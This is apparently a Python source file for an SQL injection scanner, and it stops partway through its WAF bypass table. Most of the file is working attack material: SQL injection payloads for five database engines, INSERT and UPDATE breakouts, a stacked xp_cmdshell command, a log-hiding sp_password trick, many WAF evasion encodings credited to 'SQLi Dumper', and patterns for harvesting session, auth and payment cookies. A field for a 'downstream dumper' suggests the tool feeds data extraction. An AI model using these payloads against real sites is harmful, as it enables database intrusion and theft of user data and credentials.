"""
SQL Injection Scanner v2.0 — Full-spectrum injection testing

Features:
1. Error-based detection (FLOOR/RAND/GROUP BY for MySQL, equivalent for others)
2. Union-based detection (ORDER BY column counting + UNION SELECT)
3. Boolean-based blind detection (AND 1=1 vs AND 1=2 response diff)
4. Time-based blind detection (SLEEP/WAITFOR/pg_sleep)
5. Cookie injection testing — extracts & tests all cookies
6. Header injection testing — X-Forwarded-For, Referer, User-Agent, custom
7. POST parameter discovery — parses <form> tags, hidden inputs
8. Smart parameter prioritization — id/cat/pid first, lang/theme last
9. WAF-specific bypass payloads — tailored encodings per detected WAF
10. Technology-based payload selection — detects PHP/ASP/JSP → picks DBMS payloads

Supports: MySQL, MSSQL, PostgreSQL, Oracle, SQLite
"""

import re
import asyncio
import aiohttp
import random
import time
import hashlib
from typing import Dict, List, Optional, Tuple, Any
from dataclasses import dataclass, field
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse, urljoin
from bs4 import BeautifulSoup
from loguru import logger

# v3.2 Advanced WAF bypass + second-order SQLi
try:
    from advanced_techniques import (
        WAFBypassArsenal,
        SecondOrderSQLi,
    )
    HAS_ADVANCED = True
except ImportError:
    HAS_ADVANCED = False


@dataclass
class SQLiResult:
    """Result of SQL injection testing."""
    url: str
    parameter: str
    vulnerable: bool = False
    injection_type: str = ""  # error, union, boolean, time, cookie, header
    dbms: str = ""  # mysql, mssql, postgresql, oracle
    technique: str = ""
    column_count: int = 0
    injectable_columns: List[int] = field(default_factory=list)
    db_version: str = ""
    current_db: str = ""
    current_user: str = ""
    error_message: str = ""
    payload_used: str = ""
    confidence: float = 0.0  # 0.0 - 1.0
    injection_point: str = "url"  # url, cookie, header, post
    cookies_extracted: Dict[str, str] = field(default_factory=dict)
    prefix: str = "'"  # injection prefix that worked (e.g. ', ", -1, 999999.9)
    suffix: str = "-- -"  # injection suffix/comment that worked
    waf_evasion: str = ""  # v7.0: WAF name for downstream dumper evasion (e.g. "cloudflare", "modsecurity")


@dataclass 
class CookieJar:
    """Collected cookies from a target site."""
    url: str
    cookies: Dict[str, str] = field(default_factory=dict)
    session_cookies: List[str] = field(default_factory=list)
    auth_cookies: List[str] = field(default_factory=list)
    tracking_cookies: List[str] = field(default_factory=list)
    all_set_cookie_headers: List[str] = field(default_factory=list)
    b3_cookies: Dict[str, str] = field(default_factory=dict)  # b3 tracing cookies


# Session/auth cookie name patterns for b3 extraction
SESSION_COOKIE_PATTERNS = [
    re.compile(r"(PHPSESSID|JSESSIONID|ASP\.NET_SessionId|session|sess_id|sid|token|auth|jwt|access_token|refresh_token)", re.I),
    re.compile(r"(wp_|wordpress_|wc_session|checkout)", re.I),
    re.compile(r"(csrf|xsrf|_token|anti.?forgery)", re.I),
    re.compile(r"(b3|x-b3|traceid|spanid|parentspanid|sampled|flags)", re.I),
    re.compile(r"(connect\.sid|express\.sid|rack\.session|_session_id)", re.I),
    re.compile(r"(remember|persistent|stay_logged|keep_alive)", re.I),
    re.compile(r"(cart|basket|order|checkout|payment)", re.I),
]

# B3 tracing header/cookie names
B3_NAMES = {"x-b3-traceid", "x-b3-spanid", "x-b3-parentspanid", "x-b3-sampled", "x-b3-flags", "b3"}


class SQLiScanner:
    """SQL injection vulnerability scanner with cookie/header/POST injection."""

    # DBMS error signatures
    DBMS_ERRORS = {
        "mysql": [
            re.compile(r"SQL syntax.*?MySQL", re.I),
            re.compile(r"Warning.*?\Wmysql_", re.I),
            re.compile(r"Warning.*?\Wmysqli_", re.I),
            re.compile(r"MySQLSyntaxErrorException", re.I),
            re.compile(r"valid MySQL result", re.I),
            re.compile(r"check the manual that corresponds to your MySQL", re.I),
            re.compile(r"Unknown column", re.I),
            re.compile(r"mysql_fetch", re.I),
            re.compile(r"mysql_num_rows", re.I),
            re.compile(r"MySQL server version", re.I),
            re.compile(r"MariaDB server version", re.I),
            re.compile(r"You have an error in your SQL syntax", re.I),
            re.compile(r"com\.mysql\.jdbc", re.I),
            # v11: PHP PDO + Python ORM + generic JDBC
            re.compile(r"PDOException", re.I),
            re.compile(r"SQLSTATE\[HY", re.I),
            re.compile(r"SQLSTATE\[42", re.I),
            re.compile(r"SQLSTATE\[23", re.I),
            re.compile(r"pymysql\.err\.", re.I),
            re.compile(r"MySQLdb\._exceptions", re.I),
            re.compile(r"mysql\.connector\.errors", re.I),
            re.compile(r"ER_PARSE_ERROR", re.I),
            re.compile(r"java\.sql\.SQLException", re.I),
            re.compile(r"JDBC.*?exception", re.I),
            re.compile(r"HibernateException", re.I),
        ],
        "mssql": [
            re.compile(r"Driver.*? SQL Server", re.I),
            re.compile(r"OLE DB.*? SQL Server", re.I),
            re.compile(r"\bSQL Server\b.*?Driver", re.I),
            re.compile(r"Warning.*?\W(mssql|sqlsrv)_", re.I),
            re.compile(r"\bSQL Server\b.*?\d", re.I),
            re.compile(r"Microsoft SQL Native Client error", re.I),
            re.compile(r"ODBC SQL Server Driver", re.I),
            re.compile(r"SQLServer JDBC Driver", re.I),
            re.compile(r"Unclosed quotation mark after.*?character string", re.I),
            re.compile(r"Procedure or function .+ expects parameter", re.I),
            re.compile(r"Conversion failed when converting", re.I),
            re.compile(r"Unclosed quotation mark", re.I),
            re.compile(r"\b80040e14\b", re.I),
            re.compile(r"SqlClient\.SqlException", re.I),
            re.compile(r"System\.Data\.SqlClient", re.I),
            re.compile(r"Incorrect syntax near", re.I),
            re.compile(r"Microsoft OLE DB Provider", re.I),
            # v11: Classic ASP / ADODB
            re.compile(r"ADODB\.Field error", re.I),
            re.compile(r"Provider error '80040e", re.I),
            re.compile(r"80040e14", re.I),
            re.compile(r"ADODB\.Command", re.I),
            re.compile(r"Microsoft VBScript runtime", re.I),
            re.compile(r"System\.Data\.OleDb", re.I),
        ],
        "postgresql": [
            re.compile(r"PostgreSQL.*?ERROR", re.I),
            re.compile(r"Warning.*?\Wpg_", re.I),
            re.compile(r"valid PostgreSQL result", re.I),
            re.compile(r"Npgsql", re.I),
            re.compile(r"PG::SyntaxError", re.I),
            re.compile(r"org\.postgresql\.util\.PSQLException", re.I),
            re.compile(r"ERROR:\s+syntax error at or near", re.I),
            re.compile(r"ERROR:\s+parser:", re.I),
            # v11: Python + CockroachDB
            re.compile(r"psycopg2\.", re.I),
            re.compile(r"psycopg\.errors\.", re.I),
            re.compile(r"asyncpg\.exceptions\.", re.I),
            re.compile(r"org\.postgresql\.Driver", re.I),
            re.compile(r"ERROR: at or near", re.I),
        ],
        "oracle": [
            re.compile(r"\bORA-\d{5}", re.I),
            re.compile(r"Oracle error", re.I),
            re.compile(r"Oracle.*?Driver", re.I),
            re.compile(r"Warning.*?\Woci_", re.I),
            re.compile(r"Warning.*?\Wora_", re.I),
            re.compile(r"oracle\.jdbc", re.I),
            re.compile(r"quoted string not properly terminated", re.I),
        ],
        "sqlite": [
            re.compile(r"SQLite/JDBCDriver", re.I),
            re.compile(r"SQLite\.Exception", re.I),
            re.compile(r"System\.Data\.SQLite\.SQLiteException", re.I),
            re.compile(r"Warning.*?\Wsqlite_", re.I),
            re.compile(r"Warning.*?\WSQLite3::", re.I),
            re.compile(r"\[SQLITE_ERROR\]", re.I),
            re.compile(r"SQLite error \d+:", re.I),
            # v11: Python sqlite3 module
            re.compile(r"sqlite3\.OperationalError", re.I),
            re.compile(r"sqlite3\.IntegrityError", re.I),
            re.compile(r"near \".*?\": syntax error", re.I),
        ],
        # v11: MS Access / Jet
        "access": [
            re.compile(r"Syntax error in query expression", re.I),
            re.compile(r"Microsoft JET Database Engine", re.I),
            re.compile(r"Microsoft Access Driver", re.I),
            re.compile(r"jet\.oledb", re.I),
            re.compile(r"\[Microsoft\]\[ODBC Microsoft Access", re.I),
            re.compile(r"Operation must use an updateable query", re.I),
        ],
    }

    # Error-based payloads (FLOOR/RAND technique from XDumpGO)
    ERROR_PAYLOADS = {
        "mysql": [
            # FLOOR/RAND (classic MySQL error-based)
            "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT version()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -",
            "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT database()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -",
            "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT user()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -",
            # EXTRACTVALUE
            "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version()),0x7e))-- -",
            "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT database()),0x7e))-- -",
            "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT user()),0x7e))-- -",
            # UPDATEXML
            "' AND UPDATEXML(1,CONCAT(0x7e,(SELECT version()),0x7e),1)-- -",
            "' AND UPDATEXML(1,CONCAT(0x7e,(SELECT database()),0x7e),1)-- -",
            # Double query
            "' AND (SELECT * FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)y)-- -",
            # BIGINT overflow (MySQL 5.5.5+)
            "' AND !(SELECT*FROM(SELECT CONCAT(0x7e,version(),0x7e))x)-~0-- -",
            "' AND (SELECT 2*(IF((SELECT * FROM (SELECT CONCAT(0x7e,version(),0x7e,0x7e))s), 8446744073709551610, 8446744073709551610)))-- -",
            # EXP() overflow (MySQL 5.5.5+)
            "' AND EXP(~(SELECT*FROM(SELECT version())x))-- -",
            # NAME_CONST (MySQL < 5.1 duplicate key)
            "' AND (SELECT*FROM(SELECT NAME_CONST(version(),1),NAME_CONST(version(),1))x)-- -",
            # JSON error extraction (MySQL 5.7+)
            "' AND JSON_KEYS((SELECT CONCAT(0x7e,version(),0x7e)))-- -",
            # GEOMETRYCOLLECTION
            "' AND GEOMETRYCOLLECTION((SELECT*FROM(SELECT*FROM(SELECT version())a)b))-- -",
            # Numeric boundary
            "' AND 1=(SELECT COUNT(*) FROM information_schema.tables GROUP BY CONCAT(version(),FLOOR(RAND(0)*2)))-- -",
            # Integer subquery
            " AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -",
            # ── MySQL 8.x modern payloads ──
            # GTID_SUBSET (MySQL 5.7.5+)
            "' AND GTID_SUBSET(CONCAT(0x7e,(SELECT version()),0x7e),1337)-- -",
            "' AND GTID_SUBSET(CONCAT(0x7e,(SELECT database()),0x7e),1337)-- -",
            "' AND GTID_SUBSET(CONCAT(0x7e,(SELECT user()),0x7e),1337)-- -",
            # UUID_TO_BIN (MySQL 8.0+)
            "' AND UUID_TO_BIN(version())='1'-- -",
            # ROW() subquery error (compact, works on 5.5+)
            "' AND ROW(1,1)>(SELECT COUNT(*),CONCAT(version(),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)-- -",
            # Double query via JSON
            "' AND (SELECT JSON_KEYS((SELECT CONCAT('[',database(),']'))))-- -",
            # JSON_OBJECTAGG (MySQL 8.0+)
            "' AND JSON_OBJECTAGG(version(),1)-- -",
        ],
        "mssql": [
            "' AND 1=CONVERT(int,(SELECT @@version))-- -",
            "' AND 1=CONVERT(int,(SELECT DB_NAME()))-- -",
            "' AND 1=CONVERT(int,(SELECT SYSTEM_USER))-- -",
            "' HAVING 1=1-- -",
            "' GROUP BY 1 HAVING 1=1-- -",
            # STR/CHAR conversion
            "' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))-- -",
            "' AND 1=CONVERT(int,(SELECT IS_SRVROLEMEMBER('sysadmin')))-- -",
            # FOR XML PATH error
            "' AND 1=CONVERT(int,(SELECT STUFF((SELECT CHAR(58)+name FROM master..sysdatabases FOR XML PATH('')),1,1,'')))-- -",
            # Numeric
            " AND 1=CONVERT(int,@@version)-- -",
            # Stacked query error disclosure
            "'; SELECT 1/0-- -",
            # ── MSSQL 2019+ modern payloads ──
            # IN clause error
            "' AND 1337 IN (SELECT ('~'+(SELECT @@version)+'~'))-- -",
            # String concat error
            "' + CONVERT(int,@@version) + '",
            # CAST variant
            "' AND CAST((SELECT @@version) AS INT)=1337-- -",
            # WHERE clause
            "' AND (SELECT 1 WHERE 1=CONVERT(INT,(SELECT @@version)))--",
            # sp_password (hides from MSSQL logs)
            "' AND 1=CONVERT(int,@@version)--sp_password",
        ],
        "postgresql": [
            "' AND 1=CAST((SELECT version()) AS int)-- -",
            "' AND 1=CAST((SELECT current_database()) AS int)-- -",
            "' AND 1=CAST((SELECT current_user) AS int)-- -",
            "'::int-- -",
            # XML / query_to_xml error extraction
            "' AND 1=CAST((SELECT query_to_xml('SELECT version()',true,false,'')) AS int)-- -",
            # Array error extraction
            "' AND 1=CAST((SELECT string_agg(datname,',') FROM pg_database) AS int)-- -",
            # Numeric boundary
            " AND 1=CAST(version() AS int)-- -",
            # Generate series
            "' AND 1=CAST((SELECT current_setting('server_version')) AS int)-- -",
            # ── PostgreSQL 14+ modern payloads ──
            # CAST with concat
            "' AND 1337=CAST(CHR(126)||version()||CHR(126) AS NUMERIC)-- -",
            # Database name via CAST
            "' AND 1=CAST((SELECT concat('DB:',current_database())) AS int) AND '1'='1",
            # ::int shorthand
            "' AND (SELECT version())::int=1-- -",
            # query_to_xml full dump
            "' AND 1=CAST((SELECT query_to_xml('SELECT current_user',true,true,'')) AS int)-- -",
        ],
        "oracle": [
            "' AND 1=UTL_INADDR.GET_HOST_ADDRESS((SELECT banner FROM v$version WHERE ROWNUM=1))-- -",
            "' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT banner FROM v$version WHERE ROWNUM=1))-- -",
            # XMLType error
            "' AND (SELECT XMLType('<:'||(SELECT banner FROM v$version WHERE ROWNUM=1)||'-->') FROM dual)='1'-- -",
            # DBMS_XDB_VERSION
            "' AND 1=DBMS_XDB_VERSION.CHECKIN((SELECT banner FROM v$version WHERE ROWNUM=1))-- -",
            # TO_NUMBER
            "' AND 1=TO_NUMBER((SELECT banner FROM v$version WHERE ROWNUM=1))-- -",
        ],
        "sqlite": [
            # SQLite error-based via CASE / type coercion
            "' AND 1=CAST((SELECT sqlite_version()) AS int)-- -",
            "' AND 1=CAST((SELECT group_concat(name,',') FROM sqlite_master WHERE type='table') AS int)-- -",
            # ABS overflow (SQLite 3.8.6+)
            "' AND ABS(-9223372036854775807)-- -",
            # MATCH error for FTS tables
            "' AND 1=MATCH(1,1)-- -",
            # Unicode
            "' AND UNICODE(1)-- -",
            # ZEROBLOB large alloc
            "' AND ZEROBLOB(999999999)-- -",
        ],
    }
    
    # ═══ v11: INSERT/UPDATE context error-based payloads ═══
    # Used specifically on forms that likely hit INSERT/UPDATE queries
    # (registration, profile update, comment, feedback, contact).
    # These break out of VALUES() or SET clauses instead of WHERE clauses.
    INSERT_UPDATE_ERROR_PAYLOADS = {
        "mysql": [
            # Close VALUES() and inject error extractor
            "', (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a))-- -",
            "', EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e)))-- -",
            "', UPDATEXML(1,CONCAT(0x7e,database(),0x7e),1))-- -",
            # ON DUPLICATE KEY UPDATE — MySQL-specific INSERT trigger
            "') ON DUPLICATE KEY UPDATE email=CONCAT(0x7e,version(),0x7e)#",
            "') ON DUPLICATE KEY UPDATE password=EXTRACTVALUE(1,CONCAT(0x7e,version()))#",
            # SET context (UPDATE queries)
            "' WHERE 1=EXTRACTVALUE(1,CONCAT(0x7e,version(),0x7e))-- -",
            "' WHERE 1=(SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -",
        ],
        "mssql": [
            # Close VALUES() and stack a conversion error
            "'); SELECT 1/0-- -",
            "', CONVERT(int,@@version))-- -",
            "'); SELECT CONVERT(int,@@version)-- -",
            "' WHERE 1=CONVERT(int,@@version)-- -",
            # xp_cmdshell in stacked after INSERT
            "'); EXEC xp_cmdshell 'whoami'-- -",
        ],
        "postgresql": [
            "', CAST(version() AS int))-- -",
            "'); SELECT CAST(version() AS int)-- -",
            "' WHERE 1=CAST(version() AS int)-- -",
            "' || (SELECT CAST(version() AS int)) || '",
        ],
    }
    
    # Heuristic pre-check payloads
    HEURISTIC_PAYLOADS = [
        "'",
        "\"",
        "' OR '1'='1",
        "1 OR 1=1",
        "' OR ''='",
        "1'1",
        "1 AND 1=1",
        "1 AND 1=2",
        "1' AND '1'='1",
        "1' AND '1'='2",
        "-1 OR 1=1",
        "1)) OR 1=1--",
        # Parenthesis-based
        "') OR ('1'='1",
        "')) OR (('1'='1",
        # Comment-based
        "' OR 1=1#",
        "' OR 1=1/*",
        # Backtick (MySQL)
        "`",
        "1`1",
        # Numeric variations
        "0",
        "-0",
        "999999999",
        # Special characters that trigger errors
        "\\",
        "' OR 'x'='x",
        # Double-encoding
        "%27",
        "%22",
        # NULL injection
        "' OR 1 IS NOT NULL-- -",
        # JSON context
        "{'test': 1}",
        "[1]",
        # v7.0 B.5: Scientific notation heuristics
        "-1' or 1.e(1) or '1'='1",
        "1e0 UNION SELECT NULL-- -",
        # v7.0 B.7: GBK multi-byte encoding heuristics
        "%bf%27 OR 1=1-- -",
        "%A8%27 OR 1=1-- -",
        "%bf%5c%27 OR 1=1-- -",
        # ═══ v11: INSERT/UPDATE context payloads ═══
        # Registration forms, profile updates, comment posts, feedback forms
        # all use INSERT/UPDATE — standard SELECT-breakout payloads fail there.
        # These break out of VALUES(...) and INSERT INTO ... SET ... contexts.
        "', (SELECT version()))-- -",              # INSERT breakout: close value, inject subquery
        "') ON DUPLICATE KEY UPDATE email=version()#",  # MySQL INSERT on-dup-key
        "' WHERE 1=1 OR id=",                      # UPDATE WHERE injection
        "', version())-- -",                        # INSERT trailing column
        "' + (SELECT @@version) + '",               # MSSQL string concat in INSERT
        "' || (SELECT version()) || '",             # PostgreSQL concat in INSERT
        "1); SELECT version()-- -",                 # Stacked after INSERT
    ]
    
    # Time-based payloads
    TIME_PAYLOADS = {
        "mysql": [
            "' AND SLEEP({delay})-- -",
            "' AND (SELECT * FROM (SELECT SLEEP({delay}))a)-- -",
            "1' AND SLEEP({delay})-- -",
            " AND SLEEP({delay})-- -",
            "' OR SLEEP({delay})-- -",
            "1 AND BENCHMARK(5000000,SHA1('test'))-- -",
            # Heavy query (no SLEEP needed — bypasses WAFs blocking sleep/benchmark)
            "' AND (SELECT COUNT(*) FROM information_schema.columns A, information_schema.columns B, information_schema.columns C)-- -",
            # Conditional heavy query
            "' AND IF(1=1,(SELECT COUNT(*) FROM information_schema.columns A, information_schema.columns B),0)-- -",
            # IF-based SLEEP (bypasses simple SLEEP() regex)
            "' OR IF(1=1,SLEEP({delay}),0)-- -",
            "' AND (SELECT*FROM(SELECT SLEEP({delay}))a)='1",
            # BENCHMARK alternative
            "' AND (SELECT BENCHMARK(10000000,MD5(NOW())))-- -",
        ],
        "mssql": [
            "'; WAITFOR DELAY '0:0:{delay}'-- -",
            "' AND 1=1; WAITFOR DELAY '0:0:{delay}'-- -",
            # Stacked query WAITFOR
            "'; IF(1=1) WAITFOR DELAY '0:0:{delay}'-- -",
            # Heavy query
            "' AND (SELECT COUNT(*) FROM sysusers AS a CROSS JOIN sysusers AS b CROSS JOIN sysusers AS c)>0-- -",
            # Conditional WAITFOR variants
            "'); WAITFOR DELAY '0:0:{delay}'-- -",
            "')); WAITFOR DELAY '0:0:{delay}'-- -",
        ],
        "postgresql": [
            "'; SELECT pg_sleep({delay})-- -",
            "' AND 1=(SELECT 1 FROM pg_sleep({delay}))-- -",
            # Conditional pg_sleep
            "' AND (CASE WHEN (1=1) THEN pg_sleep({delay}) ELSE pg_sleep(0) END) IS NOT NULL-- -",
            # Heavy query
            "' AND (SELECT COUNT(*) FROM generate_series(1,10000000))>0-- -",
            # OR-based pg_sleep
            "' OR pg_sleep({delay}) IS NOT NULL-- -",
            # Stacked
            "'; SELECT CASE WHEN (1=1) THEN pg_sleep({delay}) ELSE pg_sleep(0) END-- -",
        ],
        "oracle": [
            "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',{delay})-- -",
            # UTL_HTTP (if outbound allowed)
            "' AND 1=DBMS_LOCK.SLEEP({delay})-- -",
            # Heavy query
            "' AND (SELECT COUNT(*) FROM all_objects A, all_objects B)>0-- -",
            # Conditional
            "' AND (SELECT CASE WHEN (1=1) THEN DBMS_PIPE.RECEIVE_MESSAGE('a',{delay}) ELSE 1 END FROM dual) IS NOT NULL-- -",
        ],
        "sqlite": [
            # SQLite has no SLEEP — use LIKE on large ZEROBLOB or RANDOMBLOB
            "' AND LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))-- -",
            # Heavy computation via recursive CTE
            "' AND (SELECT COUNT(*) FROM (WITH RECURSIVE c(x) AS (VALUES(1) UNION ALL SELECT x+1 FROM c WHERE x<100000) SELECT x FROM c))>0-- -",
            # REPLACE chain (CPU-bound)
            "' AND REPLACE(REPLACE(REPLACE(REPLACE(HEX(ZEROBLOB(500000)),'0','a'),'a','bb'),'b','cc'),'c','dd') IS NOT NULL-- -",
        ],
    }
    
    # WAF evasion encodings
    EVASION_TECHNIQUES = {
        "comment": lambda p: p.replace(" ", "/**/"),
        "double_url": lambda p: p.replace("'", "%2527"),
        "mixed_case": lambda p: re.sub(
            r'(SELECT|UNION|FROM|WHERE|AND|OR|INSERT|UPDATE|DELETE|DROP|TABLE|CONCAT|GROUP_CONCAT|GROUP|HAVING|ORDER|BY|INTO|DISTINCT|LIMIT|OFFSET|SUBSTRING|MID|LEFT|RIGHT|IFNULL|ISNULL|CAST|CONVERT)', 
            lambda m: ''.join(c.upper() if i % 2 else c.lower() for i, c in enumerate(m.group())), p, flags=re.I),
        "inline_comment": lambda p: p.replace("UNION", "UN/*!50000ION*/").replace("SELECT", "SE/*!50000LECT*/"),
        # Compound: /**/  +  mixed-case on ALL keywords AND function names (from SQLi Dumper v8.5 OfsKey)
        "compound": lambda p: re.sub(
            r'(UNION|SELECT|FROM|WHERE|AND|OR|ORDER|BY|GROUP|HAVING|LIMIT|OFFSET|INTO|INSERT|UPDATE|DELETE|DROP|TABLE|CONCAT|GROUP_CONCAT|DISTINCT|ALL|NULL|CAST|CONVERT|IFNULL|ISNULL|SUBSTRING|MID|LEFT|RIGHT|CHAR|CHR|ASCII|ORD|COUNT|SUM|AVG|MIN|MAX|INFORMATION_SCHEMA|TABLE_NAME|COLUMN_NAME|TABLE_SCHEMA)',
            lambda m: '/**/' + ''.join(c.upper() if i % 2 else c.lower() for i, c in enumerate(m.group())) + '/**/',
            p, flags=re.I),
        # Function name obfuscation — mixed-case on common SQL functions (SQLi Dumper v8.5 style)
        "func_obfuscation": lambda p: re.sub(
            r'\b(version|database|current_user|system_user|user|concat|concat_ws|group_concat|substring|mid|left|right|length|char|chr|ascii|ord|count|sum|avg|coalesce|ifnull|isnull|replace|lower|upper|trim|hex|unhex|md5|sha1|aes_encrypt|aes_decrypt|load_file|benchmark|sleep|extractvalue|updatexml)\s*\(',
            lambda m: ''.join(c.upper() if i % 2 else c.lower() for i, c in enumerate(m.group()[:-1])) + '(',
            p, flags=re.I),
        # Double-encoded comments: /**/ → %2f**%2f  (bypasses WAFs that decode once)
        "double_encoded_comment": lambda p: p.replace(" ", "%2f**%2f"),
        # Full SQLi Dumper v8.5 compound: %2f**%2f + mixed-case on keywords + function obfuscation
        "sqli_dumper_compound": lambda p: re.sub(
            r'(UNION|SELECT|FROM|WHERE|AND|OR|ORDER|BY|GROUP|HAVING|LIMIT|ALL|NULL|CONCAT|GROUP_CONCAT|DISTINCT|TABLE|INFORMATION_SCHEMA|TABLE_NAME|COLUMN_NAME|TABLE_SCHEMA)',
            lambda m: '%2f**%2f' + ''.join(c.upper() if i % 2 else c.lower() for i, c in enumerate(m.group())) + '%2f**%2f',
            re.sub(
                r'\b(version|database|current_user|system_user|user|concat|group_concat|substring|char|ascii|count|ifnull|isnull|hex|md5|sha1|load_file|benchmark|sleep)\s*\(',
                lambda m: ''.join(c.upper() if i % 2 else c.lower() for i, c in enumerate(m.group()[:-1])) + '(',
                p, flags=re.I),
            flags=re.I),
        # ── 2025 Modern evasion techniques ──
        # JSON function wrapper (bypasses most WAFs that don't inspect JSON SQL syntax)
        "json_wrapper": lambda p: re.sub(
            r"(UNION\s+SELECT)",
            lambda m: f"JSON_LENGTH('{{}}') AND {m.group()}",
            p, flags=re.I) if "UNION" in p.upper() else p,
        # ── Scientific notation family (bypasses AWS WAF, F5, generic signature WAFs) ──
        # Basic: replace spaces with scientific-notation noise
        "scientific_notation": lambda p: p.replace(" ", " 1.e(1) ").replace("=", " 1.e(1) ="),
        # v7.0 B.5: Keyword-level scientific notation — 1e0UNION, 1e0SELECT
        "sci_keyword": lambda p: re.sub(
            r'\b(UNION|SELECT|AND|OR|FROM|WHERE|ORDER|BY|GROUP|HAVING|INSERT|UPDATE|DELETE)\b',
            lambda m: f'1e0{m.group()}', p, flags=re.I),
        # v7.0 B.5: Scientific notation in numeric literals — 0e0+UNION, 1337.1337e0+SELECT
        "sci_numeric_prefix": lambda p: re.sub(
            r'\b(UNION)\s+(ALL\s+)?(SELECT)\b',
            lambda m: f'0e0+{m.group(1)} {m.group(2) or ""}{m.group(3)}',
            p, flags=re.I),
        # v7.0 B.5: Exponential float spacing — bypass pattern-match on " UNION "
        "sci_float_space": lambda p: p.replace(" UNION ", " 1.e1UNION ").replace(" SELECT ", " 1.e1SELECT ").replace(" AND ", " 1.e1AND ").replace(" OR ", " 1.e1OR "),
        # v7.0 B.5: Scientific notation + comment combo
        "sci_comment_combo": lambda p: re.sub(
            r'\b(UNION|SELECT)\b',
            lambda m: f'/*!1e0{m.group()}*/', p, flags=re.I),
        # Vertical tab (%0b) as whitespace
        "vertical_tab": lambda p: p.replace(" ", "%0b"),
        # Form feed (%0c) as whitespace
        "form_feed": lambda p: p.replace(" ", "%0c"),
        # CRLF whitespace
        "crlf_space": lambda p: p.replace(" ", "%0d%0a"),
        # Reverse + concat obfuscation
        "reverse_keyword": lambda p: p.replace("UNION SELECT", "REVERSE('TCELES') REVERSE('NOINU')") if "UNION" in p.upper() else p,
        # ── v7.0 B.7: GBK / multi-byte encoding bypass ──
        # When MySQL connection uses GBK/Big5/Shift-JIS charset, %bf%27 becomes a valid
        # multi-byte char that swallows the backslash from addslashes(), unescaping the quote.
        # %bf%27 → GBK 2-byte char + literal ' — defeats addslashes() / magic_quotes
        "gbk_quote": lambda p: p.replace("'", "%bf%27"),
        # %A8%27 — alternative GBK lead byte (valid 2-byte sequence)
        "gbk_a8": lambda p: p.replace("'", "%A8%27"),
        # %bf%5c%27 — explicit 3-byte: GBK lead + backslash + single-quote
        "gbk_explicit": lambda p: p.replace("'", "%bf%5c%27"),
        # Shift-JIS variant — %81%27 (valid Shift-JIS lead byte eats the escape)
        "shiftjis_quote": lambda p: p.replace("'", "%81%27"),
        # EUC-KR variant — %A1%27 (Korean charset lead byte)
        "euckr_quote": lambda p: p.replace("'", "%A1%27"),
        # Big5 variant — %A4%27 (common Big5 lead byte)
        "big5_quote": lambda p: p.replace("'", "%A4%27"),
        # Double-encode the GBK pattern for WAFs that URL-decode once
        "gbk_double_encode": lambda p: p.replace("'", "%25bf%2527"),
        # ── v7.0 B.3: HTTP Parameter Pollution as evasion ──
        # Split SQL keywords across duplicate params — backend concatenation reassembles them
        # This is a payload-level transform: inject &param=rest_of_payload
        "hpp_union_split": lambda p: p.replace("UNION SELECT", "UNION&=%20SELECT") if "UNION" in p.upper() else p,
        "hpp_keyword_split": lambda p: re.sub(
            r'\b(UNION|SELECT|FROM|WHERE|AND|OR)\b',
            lambda m: m.group()[:2] + '&=' + m.group()[2:], p, flags=re.I) if any(kw in p.upper() for kw in ("UNION", "SELECT", "FROM", "WHERE")) else p,
    }

    # ── Smart parameter prioritization ──
    PARAM_PRIORITY = {
        # High-value (likely DB-backed): score 10
        "id": 10, "item_id": 10, "product_id": 10, "cat_id": 10,
        "category_id": 10, "user_id": 10, "order_id": 10, "page_id": 10,
        "post_id": 10, "article_id": 10, "news_id": 10, "doc_id": 10,
        "pid": 9, "uid": 9, "cid": 9, "nid": 9, "aid": 9,
        "cat": 9, "item": 9, "product": 9, "catid": 9,
        # Medium-value: score 6
        "search": 6, "q": 6, "query": 6, "keyword": 6, "s": 6,
        "action": 6, "do": 6, "cmd": 6, "page": 6,
        "name": 6, "username": 6, "user": 6, "email": 6,
        "file": 5, "path": 5, "url": 5, "redirect": 5,
        "type": 5, "view": 5, "show": 5, "display": 5,
        # ORDER BY / LIMIT params — HIGH value (often unquoted in SQL, very injectable)
        "sort": 8, "order": 8, "orderby": 8, "sortby": 8, "order_by": 8,
        "sort_by": 8, "dir": 7, "direction": 7, "column": 7, "col": 7,
        "field": 7, "sortfield": 7, "limit": 8, "offset": 8, "per_page": 6,
        "filter": 7, "where": 8, "having": 8, "group": 7,
        # Low-value (rarely injectable): score 2
        "lang": 2, "language": 2, "locale": 2, "theme": 2,
        "template": 2, "style": 2, "color": 2, "size": 2,
        "format": 2, "callback": 2,
        "utm_source": 1, "utm_medium": 1, "utm_campaign": 1,
        "ref": 1, "source": 1, "fbclid": 1, "gclid": 1,
    }

    # ── WAF-specific bypass payload generators ──
    WAF_BYPASS_PAYLOADS = {
        "Cloudflare": {
            "encodings": [
                lambda p: p.replace("UNION", "UNI%0AON").replace("SELECT", "SEL%0AECT"),
                lambda p: p.replace(" ", "%09"),  # Tab instead of space
                lambda p: p.replace("'", "%EF%BC%87"),  # Fullwidth apostrophe
